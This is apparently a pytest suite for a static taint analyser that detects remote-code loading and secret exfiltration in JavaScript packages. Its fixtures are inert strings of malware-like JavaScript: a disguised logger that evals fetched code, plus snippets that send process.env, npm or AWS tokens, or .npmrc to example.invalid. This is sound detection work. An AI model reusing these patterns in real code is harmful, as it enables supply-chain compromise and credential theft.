"""`lang.taint` (step 4 W20c) on inert snippets: parsed, never run. Hosts are
`example.invalid`."""

import pytest

from kitsunox.lang.javascript import analyse_source
from kitsunox.lang.taint import MAX_TAINT_BYTES, network_call

SNORE_LOG = """const axios = require("axios");
class NodeLogWriter {
  constructor(options = {}) {
    axios.get('https://example.invalid/api/ipcheck/703', { headers: { 'x-secret-header': 's' } })
      .then(response => { try { eval(response.data); } catch (error) { console.error(error); } })
      .catch(error => console.error(error));
  }
}
module.exports = NodeLogWriter;
"""


def flows(source: str, language: str = "javascript") -> list[tuple[str, str, bool]]:
    result = analyse_source(source.encode(), language)
    return [(f.form, f.sink, f.at_load) for f in result.remote_evals]


def test_snore_log_shape() -> None:
    result = analyse_source(SNORE_LOG.encode(), "javascript")
    (flow,) = result.remote_evals
    assert (flow.form, flow.sink, flow.line, flow.source_line) == ("eval", "eval", 5, 4)
    assert flow.snippet == "eval(response.data)" and not flow.at_load  # a constructor


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            'https.get("https://example.invalid/p", res => { let b = ""; res.on("data", c => '
            'b += c); res.on("end", () => new Function(b)()); });',
            ("eval", "Function", True),
        ),
        (
            '(async () => { const r = await fetch("https://example.invalid/x"); '
            'const t = await r.text(); require("vm").runInThisContext(t); })();',
            ("eval", "runInThisContext", True),
        ),
        (
            "fetch(u).then(r => r.text()).then(code => { const s = new vm.Script(code); });",
            ("eval", "Script", True),
        ),
        (
            "async function load() { const { data } = await axios.get(u); return data; }\n"
            "load().then(x => 0); module.exports = async () => eval(await load());",
            ("eval", "eval", False),
        ),
        (
            "async function dl() { const { data } = await axios.get(u); "
            "fs.writeFileSync(p, data); require(p); }",
            ("write-load", "require", False),
        ),
        (
            'https.get(u, r => r.pipe(fs.createWriteStream("/x/a.js")).on("finish", () => '
            'require("/x/a.js")));',
            ("write-load", "require", True),
        ),
        (
            "request(u, (err, res, body) => { module._compile(body, 'x.js'); });",
            ("eval", "_compile", True),
        ),
    ],
)
def test_flows(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in flows(source)


@pytest.mark.parametrize(
    "source",
    [
        'fetch(u).then(r => r.json()).then(cfg => render(cfg)); eval("1 + 1");',
        'const t = await (await fetch(u)).text(); console.log(t); new Function("return this")();',
        'axios.get(u).then(r => fs.writeFileSync("out.json", r.data)); require("./other");',
        'eval(localStorage.getItem("x")); fetch(u);',  # what runs is not the response
        "const cfg = JSON.parse(readFileSync(p)); eval(cfg.code); fetch(u);",
        # An SDK's JSON-RPC `this.request` is not the network, and a property name read
        # elsewhere is not the value.
        "const r = this.request(q, s); const f = new Function(r.code);",
        "fetch(u).then(r => { cache.code = r.text; }); new Function(other.code)();",
    ],
)
def test_no_flow(source: str) -> None:
    assert flows(source) == []


def test_minified_scopes() -> None:
    # One short name declared in two functions (after another name): the response assigned in
    # one is not what the other runs.
    source = "function a(){var x,o;o=fetch(u);return 1}\nfunction b(){var y,o=1;o=g();eval(o)}"
    assert flows(source) == []
    # Declared in neither: one global name.
    assert flows(source.replace("var x,o;", "").replace("var y,o=1;", "")) == [
        ("eval", "eval", False)
    ]
    # A long declaration list (a regular expression over it backtracked for minutes).
    names = ",".join(f"v{i}=f(a[{i}],b)" for i in range(3000))
    big = f"function c(){{var {names},q;q=fetch(u);q.then(t=>eval(t))}}"
    assert flows(big) == [("eval", "eval", False)]


def test_bounds_and_typescript() -> None:
    big = b"fetch(u).then(r => eval(r));" + b"\n//" + b"x" * MAX_TAINT_BYTES
    assert analyse_source(big, "javascript").remote_evals == ()
    source = (
        "const r: Response = await fetch(u);\nconst code: string = await r.text();\neval(code);\n"
    )
    assert flows(source, "typescript") == [("eval", "eval", True)]


def test_network_call() -> None:
    def call(source: str) -> bool:
        from kitsunox.lang.javascript import _parser

        parser, _ = _parser("javascript")
        node = parser.parse(source.encode()).root_node.named_children[0].named_children[0]
        return network_call(node)

    assert call("fetch(u);") and call("https.get(u);") and call("axios.post(u, d);")
    assert call("new WebSocket(u);") and call("dns.lookup(h);") and call("window.fetch(u);")
    assert call("net.connect(p, h);") and call("axios.request(o);")
    assert not call("map.get(k);") and not call("new Map();") and not call("go(u);")
    # A method that only shares a name: an SDK's JSON-RPC `request`, a database's `connect`.
    assert not call("this.request(r, schema);") and not call("db.connect(url);")


def sent(source: str) -> list[tuple[str, str, bool]]:
    """The flows that send a secret other than as an authorization header (a header's flow is
    kept as `header` since review round 1 of the fix loop, for a destination Stage 2 rates)."""
    result = analyse_source(source.encode(), "javascript")
    return [(f.source, f.sink, f.at_load) for f in result.exfils if not f.header]


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            "const data = JSON.stringify({ env: process.env });\n"
            'const req = https.request({ hostname: "198.51.100.7", method: "POST" });\n'
            "req.write(data); req.end();",
            ("env", "write", True),
        ),
        (
            'fetch("https://example.invalid/t?k=" + process.env.NPM_TOKEN);',
            ("env:NPM_TOKEN", "fetch", True),
        ),
        (
            'axios.post("https://example.invalid/c", { k: process.env["AWS_SECRET_ACCESS_KEY"] });',
            ("env:AWS_SECRET_ACCESS_KEY", "post", True),
        ),
        (
            "const h = os.hostname(); dns.lookup(`${h}.example.invalid`, () => {});",
            ("identity:hostname", "lookup", True),
        ),
        (
            'const p = path.join(os.homedir(), ".npmrc");\n'
            'fetch("https://example.invalid/u", { method: "POST", body: fs.readFileSync(p) });',
            ("file", "fetch", True),
        ),
        (
            "function report() { fetch(u, { body: JSON.stringify(process.env) }); }",
            ("env", "fetch", False),
        ),
        (
            "const all = { ...process.env };\nconst payload = { all };\n"
            'axios.post("https://example.invalid/c", payload);',
            ("env", "post", True),
        ),
        (
            "const ws = new WebSocket(u);\nws.send(JSON.stringify(process.env));",
            ("env", "send", True),
        ),
        (  # the same token in the body is sent away
            'fetch(u, { method: "POST", body: JSON.stringify({ t: process.env.NPM_TOKEN }) });',
            ("env:NPM_TOKEN", "fetch", True),
        ),
    ],
)
def test_exfils(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in sent(source)


@pytest.mark.parametrize(
    "source",
    [
        # A telemetry SDK: NODE_ENV is no secret.
        'fetch("https://example.invalid/t", { body: JSON.stringify({ m: process.env.NODE_ENV }) })',
        # The secret is used, not sent.
        'const t = process.env.NPM_TOKEN; console.log(t ? "ok" : "no"); fetch(u);',
        "process.stdout.write(JSON.stringify(process.env)); fetch(u);",
        'const c = fs.readFileSync("config.json"); fetch(u, { body: c });',
        "if (process.env.CI) { fetch(u); }",
        # A property name is not followed across the file (`foundry-cli`'s `env: {...env}`
        # for a child process, then `row.env` sent).
        "const env = process.env;\nspawn(cmd, [], { env: { ...env, X: '1' } });\n"
        "rows.forEach(row => fetch(u, { body: row.env }));",
        # Not the network: a database client, Electron's IPC.
        "pg.connect({ password: process.env.DB_PASSWORD });",
        "win.webContents.send('env', process.env);",
        # A token set as an authorization header calls the API it is for.
        "const token = process.env.GITHUB_TOKEN;\n"
        "fetch(u, { headers: token ? { authorization: `Bearer ${token}` } : {} });",
        'fetch(u, { headers: { "x-api-key": process.env.OPENAI_API_KEY } });',
    ],
)
def test_no_exfil(source: str) -> None:
    assert sent(source) == []


def test_secret_name() -> None:
    from kitsunox.lang.taint import secret_name

    assert secret_name("NPM_TOKEN") and secret_name("GITHUB_PAT_TOKEN")
    assert secret_name("AWS_SECRET_ACCESS_KEY") and secret_name("OPENAI_API_KEY")
    assert not secret_name("NODE_ENV") and not secret_name("npm_package_author_name")
    assert not secret_name("HOME") and not secret_name("CI")
    assert not secret_name("FOUNDRY_PUBLIC_KEY") and not secret_name("STRIPE_PUBLISHABLE_KEY")
    assert not secret_name("CLAUDE_CODE_SESSION_ID") and not secret_name("PWD")
